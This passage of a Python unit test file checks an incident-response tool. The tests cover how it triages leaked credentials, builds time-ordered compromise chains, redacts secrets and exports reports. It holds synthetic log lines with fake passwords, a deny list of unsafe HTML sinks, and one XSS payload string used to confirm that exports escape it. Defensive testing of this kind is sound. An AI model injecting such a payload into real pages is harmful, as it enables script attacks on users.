                {"n": "K3", "value": pw_far, "verdict": "in clear", "why": "readable", "shape": "12 chars",
                 "account": "svc_far", "fields": ["password field"], "channels": ["log"], "sources": ["app · log"],
                 "hosts": ["other-09"], "t0": 1700001400, "t1": 1700001400, "events": 1, "steps": [{"n": "E4"}], "hits": [2], "runs": []},
            ],
            "steps": [],
            "context": [],
        }
        account_profiles = [
            {"account": "alice", "ok": 5, "bad": 30, "locked": 1, "after_lock": True, "after_failures": [],
             "first_t": 1700001000, "last_t": 1700001200,
             "top_sources": [["198.51.100.77", 5]], "top_sourcetypes": [["XmlWinEventLog", 35]],
             "targets": [{"host": "app-01", "target": "app-01", "label": "app-01", "ok": 5, "bad": 30,
                          "after_lock": True, "t0": 1700001000, "t1": 1700001100}],
             "actions": [], "is_compromised": True, "compromise_reasons": ["logon after lockout"]},
        ]
        assess = ws_mod._assess_exposure_and_compromise(res, model, [], account_profiles, {"items": []}, [], [])
        rels = ws_mod._build_relations([], model["creds"], {}, [], {"items": []}, ["alice"], assessment=assess)
        # Add direct alice -> app-01 relation at t=1700001000 so graph SVG also contains both endpoints
        rels.append({
            "from_typ": "account", "from_val": "alice", "to_typ": "host", "to_val": "app-01",
            "label": "Logon after lockout", "cat": "logon", "sev": "high", "hard": False, "relevant": True,
            "episodes": ["E1"], "sources": ["win · sec"], "count": 5, "t0": 1700001000, "t1": 1700001100, "summary": "",
        })
        chains = ws_mod._compute_compromise_chains(res, model, rels, account_profiles, assess, ["alice"], cred_key_map={})
        assess["chains"] = chains

        self.assertEqual(chains["anchor"]["label"], "alice")
        by_tgt = {p["target"]: p for p in chains["paths"]}

        # 1. Forward-in-time svc_db: alice -> app-01 (1700001000) -> svc_db (1700001300) = confirmed ("shown by the logs") & promoted!
        self.assertEqual(by_tgt["svc_db"]["status"], "confirmed")
        self.assertEqual(by_tgt["svc_db"]["status_text"], "shown by the logs")
        self.assertNotIn("%", by_tgt["svc_db"]["likelihood_label"])
        self.assertEqual(by_tgt["svc_db"]["likelihood"], "high")
        self.assertEqual(by_tgt["svc_db"]["hop_count"], 2)
        self.assertEqual(assess["by_ref"]["K1"]["tier"], "compromise")

        # 2. Backward-in-time svc_old (t=1700000100 < alice's 1700001000 - 300s): REJECTED as not possible: happened before!
        self.assertEqual(by_tgt["svc_old"]["status"], "impossible_before")
        self.assertEqual(by_tgt["svc_old"]["status_text"], "not possible: happened before")
        self.assertEqual(by_tgt["svc_old"]["likelihood"], "unlinked")
        self.assertIn("not possible: happened before", by_tgt["svc_old"]["blocked_reason"])

        # 3. Disconnected svc_far: not linked!
        self.assertEqual(by_tgt["svc_far"]["status"], "unlinked")
        self.assertEqual(by_tgt["svc_far"]["status_text"], "not linked")
        self.assertEqual(by_tgt["svc_far"]["likelihood"], "unlinked")
        self.assertIn("not linked", by_tgt["svc_far"]["blocked_reason"])

        # 4. Zero clear-text secrets inside chains payload
        chains_json = json.dumps(chains)
        for sec in (pw_fwd, pw_old, pw_far):
            self.assertNotIn(sec, chains_json)

        # 5. PDF Vector SVG renders compromise chain overlay, anchor badge & Section 1.1 chain column
        creds_rows = ws_mod.creds_payload(model, res, assessment=assess)
        snap = {
            "title": "Chain Case", "keys": ["alice"], "period": [1700000000, 1700002000], "written": 1700002000,
            "kpis": {"episodes_signal": 2, "high_sev_count": 1}, "answers": [], "series": {},
            "assessment": {k: v for k, v in assess.items() if k != "by_ref"},
            "episodes": [], "relations": rels,
            "entities": [{"value": "alice", "typ": "account", "kind": "account", "key": True, "sev": "high", "sources": ["win · sec"]}],
            "logons": {}, "http_analysis": {}, "indicators": [], "actions": [], "scope": [],
        }
        page = pdf_report.render_pdf_report("Chain Case", snap, creds=creds_rows, marked=[])
        self.assertIn('class="pdf-chain-overlay"', page)
        self.assertIn("★ MAIN ANCHOR", page)
        self.assertIn("Chain from alice", page)
        self.assertIn("not possible: happened before", page)
        self.assertIn("shown by the logs", page)
        before_creds = page[:page.index("<h2>Credentials found</h2>")]
        for sec in (pw_fwd, pw_old, pw_far):
            self.assertNotIn(sec, before_creds)

    def test_reconciliation_prevents_likely_compromise_plus_out_of_time_order_or_weak_conflict(self):
        """Release 18.25: Reconciles Exposure Assessment with Time-Consistent Chains so a credential with
        host-only proximity (no direct account abuse) is NEVER labeled both 'Likely Compromise' AND
        'Out of time order' / 'Weak'; overlapping multi-day sessions score High (dt=0); and accounts
        with independent abuse are labeled 'Independent abuse' instead of conflicting."""
        from voyager.analyzers.incident import workspace as ws_mod

        day = 86400
        t_anchor = 1700000000
        res = {
            "hits": [
                # K1: host-only exploit/IDS on web-01, but K1 leaked 2 days BEFORE alice -> must demote!
                {"t": t_anchor - 2 * day, "host": "web-01", "idx": "app", "st": "log", "raw": "user=old_svc password=OldHostLeak1!"},
                # K2: overlaps alice's 10-day continuous session on web-01 at day 5 -> dt=0 -> High chain!
                {"t": t_anchor + 5 * day, "host": "web-01", "idx": "app", "st": "log", "raw": "user=mid_svc password=MidOverlap2!"},
                # K3: direct independent account abuse (lockout-then-OK) 2 days BEFORE alice -> stays compromise + 'independent'!
                {"t": t_anchor - 2 * day, "host": "db-02", "idx": "app", "st": "log", "raw": "user=indep_usr password=IndepAbuse3!"},
            ],
            "logons": {"analysis": {"logons": 50}},
        }
        model = {
            "creds": [
                {"n": "K1", "value": "OldHostLeak1!", "verdict": "in clear", "why": "readable", "shape": "13 chars",
                 "account": "old_svc", "fields": ["password field"], "channels": ["log"], "sources": ["app · log"],
                 "hosts": ["web-01"], "t0": t_anchor - 2 * day, "t1": t_anchor - 2 * day, "events": 1, "steps": [{"n": "E1"}], "hits": [0], "runs": []},
                {"n": "K2", "value": "MidOverlap2!", "verdict": "in clear", "why": "readable", "shape": "12 chars",
                 "account": "mid_svc", "fields": ["password field"], "channels": ["log"], "sources": ["app · log"],
                 "hosts": ["web-01"], "t0": t_anchor + 5 * day, "t1": t_anchor + 5 * day, "events": 1, "steps": [{"n": "E2"}], "hits": [1], "runs": []},
                {"n": "K3", "value": "IndepAbuse3!", "verdict": "in clear", "why": "readable", "shape": "12 chars",
                 "account": "indep_usr", "fields": ["password field"], "channels": ["log"], "sources": ["app · log"],
                 "hosts": ["db-02"], "t0": t_anchor - 2 * day, "t1": t_anchor - 2 * day, "events": 1, "steps": [{"n": "E3"}], "hits": [2], "runs": []},
            ],
            "steps": [],
            "context": [],
        }
        account_profiles = [
            {"account": "alice", "ok": 40, "bad": 10, "locked": 1, "after_lock": True, "after_failures": [],
             "first_t": t_anchor, "last_t": t_anchor + 10 * day,
             "top_sources": [["198.51.100.77", 40]], "top_sourcetypes": [["XmlWinEventLog", 50]],
             "targets": [{"host": "web-01", "target": "web-01", "label": "web-01", "ok": 40, "bad": 10,
                          "after_lock": True, "t0": t_anchor, "t1": t_anchor + 10 * day}],
             "actions": [], "is_compromised": True, "compromise_reasons": ["logon after lockout"]},
            {"account": "indep_usr", "ok": 5, "bad": 25, "locked": 1, "after_lock": True, "after_failures": [],
             "first_t": t_anchor - 2 * day, "last_t": t_anchor - 2 * day + 60,
             "top_sources": [["203.0.113.55", 5]], "top_sourcetypes": [["XmlWinEventLog", 30]],
             "targets": [{"host": "db-02", "target": "db-02", "label": "db-02", "ok": 5, "bad": 25,
                          "after_lock": True, "t0": t_anchor - 2 * day, "t1": t_anchor - 2 * day + 60}],
             "actions": [], "is_compromised": True, "compromise_reasons": ["logon after lockout"]},
        ]
        # web-01 has an HTTP exploit, so BEFORE reconciliation K1 gets initial tier='compromise' (host-only, no direct_abuse)
        http_analysis = {"items": [{"stage": "exploitation", "category_label": "SQLi", "site": "web-01", "episodes": ["E9"]}]}
        assess = ws_mod._assess_exposure_and_compromise(res, model, [], account_profiles, http_analysis, [], [])
        rels = ws_mod._build_relations([], model["creds"], {}, [], http_analysis, ["alice"], assessment=assess)
        ws_mod._compute_compromise_chains(res, model, rels, account_profiles, assess, ["alice"], cred_key_map={})

        # 1. K1 (old_svc, 2 days BEFORE alice, no direct abuse): demoted out of 'compromise' -> NO conflict!
        k1 = assess["by_ref"]["K1"]
        self.assertNotEqual(k1["tier"], "compromise")
        self.assertEqual(k1["tier"], "log_leak")
        self.assertIn("not possible: happened before", k1["chain_blocked"])

        # 2. K2 (mid_svc, day 5 overlapping alice's [day 0..10] on web-01): confirmed forward chain & compromise!
        k2 = assess["by_ref"]["K2"]
        self.assertEqual(k2["tier"], "compromise")
        self.assertEqual(k2["chain_status"], "confirmed")
        self.assertEqual(k2["chain_status_text"], "shown by the logs")
        self.assertEqual(k2["chain_likelihood"], "high")

        # 3. K3 (indep_usr, own lockout-then-OK + external IP before alice): stays 'compromise' + 'independent' (no conflict!)
        k3 = assess["by_ref"]["K3"]
        self.assertEqual(k3["tier"], "compromise")
        self.assertEqual(k3["chain_likelihood"], "independent")
        self.assertIn("independent activity", k3["chain_label"].lower())

        # 4. Global invariant: ZERO credentials anywhere can be 'compromise' while 'unlinked' or 'weak'!
        for c in assess["credentials"]:
            if c["tier"] == "compromise":
                self.assertNotIn(c["chain_likelihood"], ("unlinked", "weak"))

    def test_password_quality_word_digits_triage_and_pdf_badges(self):
        """Release 18.27: Lowercase `<word><digits>` clear passwords are tagged `Word+Digits` and treated
        as hygiene `log_leak` when no attack/network signal exists, while strong passwords stay `at_risk`
        and both quality badges render in creds_payload and PDF Section 4."""
        from voyager.analyzers.incident import creds as cr, pdf_report, workspace as ws_mod
        res = {
            "period": [1700000000, 1700003600],
            "hits": [
                {"t": 1700001000, "host": "app-01", "idx": "app", "st": "log", "raw": "user=svc_id password=server12 ok"},
                {"t": 1700002000, "host": "app-02", "idx": "app", "st": "log", "raw": "user=svc_real password=S3cr3t!Pass99 ok"},
            ],
            "findings": [], "series": {}, "logons": {"rows": [], "accounts": {}},
        }
        model = {
            "steps": [],
            "creds": [
                {"n": "K1", "value": "server12", "verdict": cr.CLEAR, "why": "clear", "shape": cr.shape("server12"),
                 "account": "svc_id", "fields": ["password field"], "channels": ["log"], "sources": ["app · log"],
                 "hosts": {"app-01"}, "t0": 1700001000, "t1": 1700001000, "events": 1, "steps": [], "hits": [0], "runs": []},
                {"n": "K2", "value": "S3cr3t!Pass99", "verdict": cr.CLEAR, "why": "clear", "shape": cr.shape("S3cr3t!Pass99"),
                 "account": "svc_real", "fields": ["password field"], "channels": ["log"], "sources": ["app · log"],
                 "hosts": {"app-02"}, "t0": 1700002000, "t1": 1700002000, "events": 1, "steps": [], "hits": [1], "runs": []},
            ],
        }
        assess = ws_mod._assess_exposure_and_compromise(res, model, [], [], {"items": []}, [], [])
        self.assertEqual(assess["by_ref"]["K1"]["quality"], "identifier_like")
        self.assertEqual(assess["by_ref"]["K1"]["quality_label"], "Word+Digits")
        self.assertEqual(assess["by_ref"]["K1"]["tier"], "log_leak")
        self.assertEqual(assess["by_ref"]["K2"]["quality"], "strong")
        self.assertEqual(assess["by_ref"]["K2"]["tier"], "at_risk")
        self.assertEqual(assess["summary"]["quality_counts"]["identifier_like"], 1)
        self.assertEqual(assess["summary"]["quality_counts"]["strong"], 1)

        creds_rows = ws_mod.creds_payload(model, res=res, assessment=assess)
        self.assertEqual(creds_rows[0]["quality_label"], "Word+Digits")
        self.assertEqual(creds_rows[1]["quality_label"], "Strong")
        snap = {"title": "Quality test", "keys": [], "period": res["period"], "series": {}, "kpis": {},
                "how_it_started": "", "answers": [], "episodes": [], "links": [], "entities": [], "relations": [],
                "sources_graph": [], "http_analysis": {"items": [], "stats": {}}, "assessment": assess,
                "logons": {"summary": "", "rows": [], "accounts": []}, "indicators": [], "actions": [], "scope": []}
        page = pdf_report.render_pdf_report("Quality test", snap, creds=creds_rows, marked=[])
        self.assertIn("Word+Digits", page)
        self.assertIn("Strong", page)

    def test_direct_binary_pdf_download_and_pure_python_fallback(self):
        """Release 18.28: ?what=pdf-file (GET & POST with live graph positions) directly returns a valid
        binary application/pdf attachment, and the zero-dependency pure-Python fallback produces a valid
        multi-page PDF respecting mask_creds and Y2/L2 credential isolation."""
        from voyager.analyzers.incident import pdf_binary

        # 1. Pure-Python fallback produces valid %PDF-1.4 with %%EOF and respects mask_creds
        got = self.client().get("/api/inv/case/workspace").get_json()
        creds = [{"ref": "K1", "cred_type": "Password", "quality_label": "Strong", "tier_label": "Likely Compromise",
                  "account": "alice", "value": SECRET, "verdict": "in clear", "hosts": ["web-01"]}]
        raw_pdf, eng = pdf_binary.generate_pdf_report("Binary Test", got, creds=creds, marked=[], allow_browser=False)
        self.assertEqual(eng, "pure-python")
        self.assertTrue(raw_pdf.startswith(b"%PDF-1.4"))
        self.assertIn(b"%%EOF", raw_pdf[-64:])
        self.assertGreater(len(raw_pdf), 1000)

        masked_pdf, _ = pdf_binary.generate_pdf_report(
            "Masked Test", got, creds=creds, marked=[], options={"mask_creds": True}, allow_browser=False,
        )
        self.assertTrue(masked_pdf.startswith(b"%PDF-1.4"))
        # Decompress streams to confirm secret is completely absent when mask_creds=True
        import re as _re, zlib as _zlib
        streams = b"\n".join(
            _zlib.decompress(m.group(1))
            for m in _re.finditer(rb"stream\n(.*?)\nendstream", masked_pdf, _re.S)
        )
        self.assertNotIn(SECRET.encode("latin-1"), streams)
        self.assertIn(b"REDACTED - K1", streams)

        # 2. HTTP endpoint POST & GET ?what=pdf-file returns application/pdf attachment directly
        r_post = self.client().post(
            "/api/inv/case/workspace/export?what=pdf-file",
            json={"positions": {"key:203.0.113.9": {"x": 120.5, "y": -45.0}}, "include_base": False, "show_raw": True},
        )
        self.assertEqual(r_post.status_code, 200)
        self.assertEqual(r_post.mimetype, "application/pdf")
        self.assertIn("attachment", r_post.headers.get("Content-Disposition", ""))
        self.assertIn("case-executive-report.pdf", r_post.headers.get("Content-Disposition", ""))
        self.assertTrue(r_post.data.startswith(b"%PDF-"))
        self.assertIn(b"%%EOF", r_post.data[-128:])

        r_get = self.client().get("/api/inv/case/workspace/export?what=pdf-file")
        self.assertEqual(r_get.status_code, 200)
        self.assertEqual(r_get.mimetype, "application/pdf")
        self.assertTrue(r_get.data.startswith(b"%PDF-"))

    def test_scrubber_never_infects_endpoints_usernames_or_cascades_leaked_word(self):
        """Release 18.29: _make_scrubber must NEVER inject 'leaked' into endpoints, hostnames, or usernames
        when creds contain short values ('1', 'id', 'api', 'dev'), Word+Digits ('server1'), account names,
        or overlapping substrings — while still scrubbing real clear passwords before Credentials found."""
        from voyager.analyzers.incident import pdf_report
        snap = {
            "entities": [
                {"typ": "account", "kind": "account", "value": "alice1", "key": True},
                {"typ": "host", "kind": "host", "value": "server1.corp.local", "key": False},
            ],
            "logons": {"accounts": [{"account": "jdoe"}], "rows": []},
            "sources_graph": [{"name": "api · web:access"}],
        }
        creds = [
            {"ref": "K1", "value": "1", "verdict": "in clear", "account": ""},
            {"ref": "K2", "value": "id", "verdict": "in clear", "account": ""},
            {"ref": "K3", "value": "api", "verdict": "in clear", "account": ""},
            {"ref": "K4", "value": "dev", "verdict": "in clear", "account": ""},
            {"ref": "K5", "value": "server1", "verdict": "in clear", "account": ""},
            {"ref": "K6", "value": "alice1", "verdict": "in clear", "account": "alice1"},
            {"ref": "K7", "value": "word", "verdict": "in clear", "account": ""},
            {"ref": "K8", "value": SECRET, "verdict": "in clear", "account": "jdoe"},
            {"ref": "K9", "value": "Tr0ub4d0r!99", "verdict": "in clear", "account": ""},
        ]
        scrub = pdf_report._make_scrubber(creds, snap=snap)
        # Endpoints, hostnames, and usernames remain 100% intact (ZERO 'leaked' injection!)
        self.assertEqual(scrub("https://server1.corp.local/api/v1/dev/id/users"),
                         "https://server1.corp.local/api/v1/dev/id/users")
        self.assertEqual(scrub("svc_server1_dev"), "svc_server1_dev")
        self.assertEqual(scrub("alice1"), "alice1")
        self.assertEqual(scrub("jdoe"), "jdoe")
        # Real clear passwords ARE scrubbed cleanly without cascade corruption or 'leaked'
        out1 = scrub(f"curl -u jdoe:{SECRET} https://server1.corp.local/api/v1/login")
        self.assertNotIn(SECRET, out1)
        self.assertNotIn("leaked", out1.lower())
        self.assertIn("https://server1.corp.local/api/v1/login", out1)
        self.assertIn("password (jdoe)", out1)
        out2 = scrub("GET /auth?password=Tr0ub4d0r!99&id=1")
        self.assertNotIn("Tr0ub4d0r!99", out2)
        self.assertNotIn("leaked", out2.lower())
        self.assertIn("[redacted password]", out2)
        self.assertIn("&id=1", out2)

    def test_ephemeral_tokens_stay_log_leak_and_word_digits_or_hex_not_auto_pivoted(self):
        """Release 18.30 (Findings C3 & D4): ephemeral tokens/JWTs stay log_leak even on hosts with
        medium detections, hex trace IDs are tokens, and Word+Digits strings are not auto-expanded."""
        from voyager import cred_seeds
        from voyager.analyzers.incident import creds as cr, workspace as ws_mod
        # 16+ char hex trace IDs are tokens, not clear passwords; Word+Digits are not auto-pivoted
        self.assertEqual(cr.verdict("0f9a2b3c4d5e6f7a")[0], cr.TOKEN)
        self.assertFalse(cred_seeds.is_password("server12"))
        self.assertFalse(cred_seeds.is_password("0f9a2b3c4d5e6f7a"))
        self.assertTrue(cred_seeds.is_password("S3cr3t!Pass99"))
        # Ephemeral JWT/session token on a host with a medium detection stays log_leak (NOT at_risk!)
        jwt_v = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1MSJ9.abc123def456"
        res = {
            "period": [1700000000, 1700003600],
            "hits": [{"t": 1700001000, "host": "api-01", "idx": "api", "st": "access",
                      "raw": f"Authorization: Bearer {jwt_v}"}],
            "findings": [{"id": "d1", "rule": "ids.alert", "cat": "ids", "sev": "medium",
                          "title": "IDS alert", "source": "ids · alerts", "idx": "ids", "st": "alerts",
                          "t0": 1700001000, "t1": 1700001000, "count": 1, "hits": [0]}],
            "series": {}, "logons": {"rows": [], "accounts": {}},
        }
        model = {
            "steps": [],
            "creds": [{"n": "K1", "value": jwt_v, "verdict": cr.TOKEN, "why": "token", "shape": cr.shape(jwt_v),
                       "account": "", "fields": ["Authorization header"], "channels": ["url"],
                       "sources": ["api · access"], "hosts": {"api-01"}, "t0": 1700001000, "t1": 1700001000,
                       "events": 1, "steps": [], "hits": [0], "runs": []}],
        }
        assess = ws_mod._assess_exposure_and_compromise(res, model, [], [], {"items": []}, [], [])
        self.assertEqual(assess["by_ref"]["K1"]["tier"], "log_leak")

    def test_the_export_is_one_self_contained_report_with_the_marks(self):
        """R12: one HTML file holding the interactive Maltego workspace, timeline, focused report and marks,
        nothing fetched: it opens offline and never uses unsafe HTML sinks."""
        got = self.client().get("/api/inv/case/workspace").get_json()
        e10 = next(e for e in got["episodes"] if e["id"] == "E10")
        self.client().post("/api/inv/case/workspace/baseline", json={"key": e10["key"], "on": True})
        try:
            r = self.client().get("/api/inv/case/workspace/export")
        finally:
            self.client().post("/api/inv/case/workspace/baseline", json={"key": e10["key"], "on": False})
        self.assertEqual(r.status_code, 200)
        self.assertIn("attachment", r.headers["Content-Disposition"])
        self.assertTrue(r.headers["Content-Disposition"].rstrip('"').endswith(".html"))
        page = r.get_data(as_text=True)
        self.assertTrue(page.startswith("<!DOCTYPE html>"))
        for part in ("<style>", "<script>", 'name="darkreader-lock"', 'id="ws-canvas"', 'id="ws-report"', 'id="ws-timeline"',
                     'id="ws-snap"', 'id="ws-creds"', 'id="ws-marks"', '"offline": true', "@media print"):
            self.assertIn(part, page)
        self.assertIn('"E10"', page[page.index('id="ws-marks"'):page.index('id="ws-snap"')])
        # Secret appears ONLY in ws-creds, NEVER in ws-snap
        snap_block = page[page.index('id="ws-snap"'):page.index('id="ws-creds"')]
        creds_block = page[page.index('id="ws-creds"'):]
        self.assertNotIn(SECRET, snap_block)
        self.assertIn(SECRET, creds_block)
        for part in ('"claims"', '"witnesses"'):                      # E(f): the same claims and witnesses offline
            self.assertIn(part, snap_block)
        for bad in ("inner" + "HTML", "outer" + "HTML", "insertAdjacent" + "HTML", "document." + "write"):
            self.assertNotIn(bad, page)
        for remote in ('src="http', "src='http", "<link", "@import", "url(http"):
            self.assertNotIn(remote, page)
        self.assertEqual(self.client().get("/api/inv/nosuch/workspace/export").status_code, 404)

    def test_export_escapes_hostile_xss_strings(self):
        from voyager.analyzers import incident
        hostile = '</script><script>alert(1)</script><img src=x onerror=alert(1)>'
        snap = dict(self.client().get("/api/inv/case/workspace").get_json(), title=hostile)
        page = incident.export_page(hostile, "", [], snap=snap, creds=[{"ref": "K1", "value": hostile}])
        self.assertNotIn(hostile, page)
        self.assertIn("&lt;/script&gt;", page)
        self.assertIn("\\u003c/script\\u003e", page)

    def test_the_workbook_is_exported_beside_it(self):
        r = self.client().get("/api/inv/case/workspace/export?what=workbook")
        self.assertEqual(r.status_code, 200)
        self.assertTrue(r.headers["Content-Disposition"].rstrip('"').endswith(".xlsx"))
        self.assertTrue(r.get_data().startswith(b"PK"))

    def test_a_workbook_another_analysis_replaced_is_never_served(self):
        """Audit A2/A3: the investigation page's file link and the export serve the workbook only while the file is
        the one the current generation wrote; a later analysis that replaced it gets 409 on both."""
        import os
        import sqlite3
        from unittest import mock
        from voyager.analyzers.incident import workspace
        ed = self.wb.core.INV_ROOT / "case" / "entities"
        f = published.path(ed, "incident_events.xlsx")
        routes = ("/inv/case/files/entities/incident_events.xlsx", "/inv/case/files/entities/INCIDENT_EVENTS.xlsx",
                  "/api/inv/case/workspace/export?what=workbook")
        for r in routes:
            got = self.client().get(r)
            self.assertEqual(got.status_code, 200, r)
            self.assertTrue(got.get_data().startswith(b"PK"))
            got.close()
        keep = f.read_bytes()

        def restore():
            t = ed / "restore.tmp"
            t.write_bytes(keep)
            os.replace(t, f)
            workspace.mark_workbook(ed, workspace.read_bundle(ed)["generation"], os.stat(f))
        self.addCleanup(restore)
        t = ed / "next.tmp"                              # the next analysis moved its workbook in, not marked yet
        t.write_bytes(keep)
        os.replace(t, f)
        for r in routes:
            self.assertEqual(self.client().get(r).status_code, 409, r)
        # audit B1: a store that cannot be read right now binds nothing: try again, never serve the file unchecked
        with mock.patch.object(workspace.store, "_connect_ro", side_effect=sqlite3.OperationalError("database is locked")):
            for r in routes:
                self.assertEqual(self.client().get(r).status_code, 503, r)

    def test_the_workspace_offers_the_export(self):
        page = self.client().get("/investigations/case/workspace").get_data(as_text=True)
        self.assertIn('id="ws-export"', page)
        self.assertIn('id="ws-export-book"', page)

    def test_the_investigation_links_its_workspace(self):
        page = (ROOT / "app" / "templates" / "investigation.html").read_text(encoding="utf-8")
        self.assertIn("url_for('workbench.workspace_page', slug=inv.slug)", page)

    def test_triage_contradictions_eliminated_and_junk_entities_blocked(self):
        """Release 18.34 (Bugs #3 & #5):
        - Independent abuse NEVER displays a '<key> -> ...' trail.
        - Likely Compromise NEVER coexists with 'Out of time order'.
        - Blast Radius for one account NEVER cites a different account's lockout.
        - Junk accounts ('the', 'files', 'and') and junk hosts ('n') never enter Blast Radius or chains."""
        from voyager.analyzers.incident import workspace as ws_mod

        # 1. Cross-domain accounts with the same bare name must NOT cross-match profiles;
        #    same-account DOMAIN\user + user merges cleanly without citing a different account spelling.
        self.assertFalse(ws_mod._same_acct("alice@alpha.example", "alice@beta.example"))
        self.assertFalse(ws_mod._same_acct("DOM1\\alice", "DOM2\\alice"))
        self.assertFalse(ws_mod._same_acct("admin@alpha.example", "admin"))
        self.assertTrue(ws_mod._same_acct("CORP\\jsmith", "jsmith"))

        res = {
            "hits": [
                {"t": 1700001000, "host": "app-01", "idx": "app", "st": "log", "raw": "user=alice@beta.example password=BetaPass99!"},
                {"t": 1700001100, "host": "app-01", "idx": "app", "st": "log", "raw": "user=CORP\\jsmith password=SmithPass99!"},
                {"t": 1700001200, "host": "n", "idx": "app", "st": "log", "raw": "user=the password=JunkPass99!"},
            ],
            "logons": {"analysis": {"logons": 20}},
        }
        model = {
            "creds": [
                {"n": "K1", "value": "BetaPass99!", "verdict": "in clear", "why": "readable", "shape": "11 chars",
                 "account": "alice@beta.example", "fields": ["password field"], "channels": ["log"],
                 "sources": ["app · log"], "hosts": ["app-01"], "t0": 1700001000, "t1": 1700001000,
                 "events": 1, "steps": [{"n": "E1"}], "hits": [0], "runs": []},
                {"n": "K2", "value": "SmithPass99!", "verdict": "in clear", "why": "readable", "shape": "12 chars",
                 "account": "CORP\\jsmith", "fields": ["password field"], "channels": ["log"],
                 "sources": ["app · log"], "hosts": ["app-01"], "t0": 1700001100, "t1": 1700001100,
                 "events": 1, "steps": [{"n": "E2"}], "hits": [1], "runs": []},
                {"n": "K3", "value": "JunkPass99!", "verdict": "in clear", "why": "readable", "shape": "11 chars",
                 "account": "the", "fields": ["password field"], "channels": ["log"],
                 "sources": ["app · log"], "hosts": ["n"], "t0": 1700001200, "t1": 1700001200,
                 "events": 1, "steps": [{"n": "E3"}], "hits": [2], "runs": []},
            ],
            "steps": [],
        }
        profs = [
            {"account": "alice@alpha.example", "ok": 5, "bad": 15, "locked": 2, "after_lock": True, "after_failures": [],
             "top_sources": [["192.0.2.10", 5]], "top_sourcetypes": [["win", 20]], "targets": [], "actions": []},
            {"account": "jsmith", "ok": 3, "bad": 10, "locked": 1, "after_lock": True, "after_failures": [],
             "top_sources": [["192.0.2.11", 3]], "top_sourcetypes": [["win", 13]], "targets": [], "actions": []},
        ]
        assess = ws_mod._assess_exposure_and_compromise(res, model, [], profs, {"items": []}, [], [])
        # alice@beta.example must NOT inherit alice@alpha.example's lockout!
        self.assertNotEqual(assess["by_ref"]["K1"]["tier"], "compromise")
        self.assertFalse(any("alice@alpha.example" in r for r in assess["by_ref"]["K1"]["risk_reasons"]))
        # CORP\jsmith merges with jsmith cleanly without citing a mismatched account name
        br_assets = {b["asset"].lower(): b for b in assess["blast_radius"]}
        self.assertNotIn("the", br_assets)
        self.assertNotIn("n", br_assets)
        self.assertNotIn("corp\\jsmith", br_assets)
        self.assertIn("jsmith", br_assets)
        self.assertNotIn("Account ", " ".join(br_assets["jsmith"]["reasons"]))

        # 2. Compromise chain invariants:
        #    (a) Weak link + direct_abuse -> Independent abuse with EMPTY hops (no anchor trail!)
        #    (b) Out-of-time-order link + direct_abuse -> Independent abuse WITHOUT 'Out of time order'
        #    (c) Out-of-time-order link + NO direct_abuse -> never Likely Compromise
        #    (d) Junk node 'the' -> excluded from paths
        relations = [
            # Anchor -> weak 2-hop chain -> target_weak (strength = 0.35 * 0.35 * 0.9 < 0.35 -> weak)
            {"from_typ": "account", "from_val": "anchor_user", "to_typ": "host", "to_val": "hop-1",
             "cat": "change", "sev": "low", "label": "seen on", "t0": 1700001000, "t1": 1700001000},
            {"from_typ": "host", "from_val": "hop-1", "to_typ": "account", "to_val": "target_weak",
             "cat": "change", "sev": "low", "label": "seen on", "t0": 1700001100, "t1": 1700001100},
            # hop-1 -> out-of-time-order edges (ended BEFORE anchor reached hop-1 at 1700001000)
            {"from_typ": "host", "from_val": "hop-1", "to_typ": "account", "to_val": "target_ooo_direct",
             "cat": "logon", "sev": "high", "label": "logon", "t0": 1699900000, "t1": 1699900100},
            {"from_typ": "host", "from_val": "hop-1", "to_typ": "account", "to_val": "target_ooo_passive",
             "cat": "logon", "sev": "high", "label": "logon", "t0": 1699900000, "t1": 1699900100},
            # Junk account 'the'
            {"from_typ": "account", "from_val": "anchor_user", "to_typ": "account", "to_val": "the",
             "cat": "logon", "sev": "high", "label": "logon", "t0": 1700001200, "t1": 1700001200},
        ]
        synth_assess = {
            "summary": {"compromise_creds": 3, "at_risk_creds": 0, "log_leak_count": 0, "compromise_count": 3, "at_risk_count": 0},
            "credentials": [
                {"ref": "K10", "account": "target_weak", "hosts": ["hop-1"], "tier": "compromise",
                 "tier_label": "Likely Compromise", "direct_abuse": True, "is_hygiene_ctx": False,
                 "risk_reasons": ["Succeeded logging on AFTER lockout"], "mitigating": []},
                {"ref": "K11", "account": "target_ooo_direct", "hosts": [], "tier": "compromise",
                 "tier_label": "Likely Compromise", "direct_abuse": True, "is_hygiene_ctx": False,
                 "risk_reasons": ["Succeeded logging on AFTER lockout"], "mitigating": []},
                {"ref": "K12", "account": "target_ooo_passive", "hosts": [], "tier": "compromise",
                 "tier_label": "Likely Compromise", "direct_abuse": False, "is_hygiene_ctx": False,
                 "risk_reasons": [], "mitigating": []},
            ],
            "blast_radius": [
                {"kind": "Account", "asset": "target_weak", "tier": "compromise", "tier_label": "Likely Compromise",
                 "direct_abuse": True, "reasons": ["Succeeded logging on AFTER lockout"]},
                {"kind": "Account", "asset": "target_ooo_direct", "tier": "compromise", "tier_label": "Likely Compromise",
                 "direct_abuse": True, "reasons": ["Succeeded logging on AFTER lockout"]},
                {"kind": "Account", "asset": "target_ooo_passive", "tier": "compromise", "tier_label": "Likely Compromise",
                 "direct_abuse": False, "reasons": ["Exposed"]},
            ],
        }
        chains = ws_mod._compute_compromise_chains(
            res={}, model={}, relations=relations,
            account_profiles=[{"account": "anchor_user", "after_lock": True, "first": 1700001000}],
            assessment=synth_assess, keys=["anchor_user"], cred_key_map={},
        )
        by_tgt = {p["target"]: p for p in chains["paths"]}
        self.assertNotIn("the", by_tgt)
        # (a) Independent abuse has EMPTY hops (never '<key> -> ...')
        self.assertEqual(by_tgt["target_weak"]["likelihood"], "independent")
        self.assertEqual(by_tgt["target_weak"]["hops"], [])
        self.assertEqual(synth_assess["credentials"][0]["chain_hops"], [])
        # (b) Independent abuse NEVER carries 'Out of time order'
        self.assertEqual(by_tgt["target_ooo_direct"]["likelihood"], "independent")
        self.assertEqual(by_tgt["target_ooo_direct"]["hops"], [])
        self.assertNotIn("Out of time order", by_tgt["target_ooo_direct"]["blocked_reason"])
        # (c) Out-of-time-order without direct abuse is demoted out of Likely Compromise
        for p in chains["paths"]:
            if p.get("tier") == "compromise":
                self.assertFalse(str(p.get("blocked_reason") or "").startswith("Out of time order"))
        for c in synth_assess["credentials"]:
            if c.get("tier") == "compromise":
                self.assertFalse(str(c.get("chain_blocked") or "").startswith("Out of time order"))
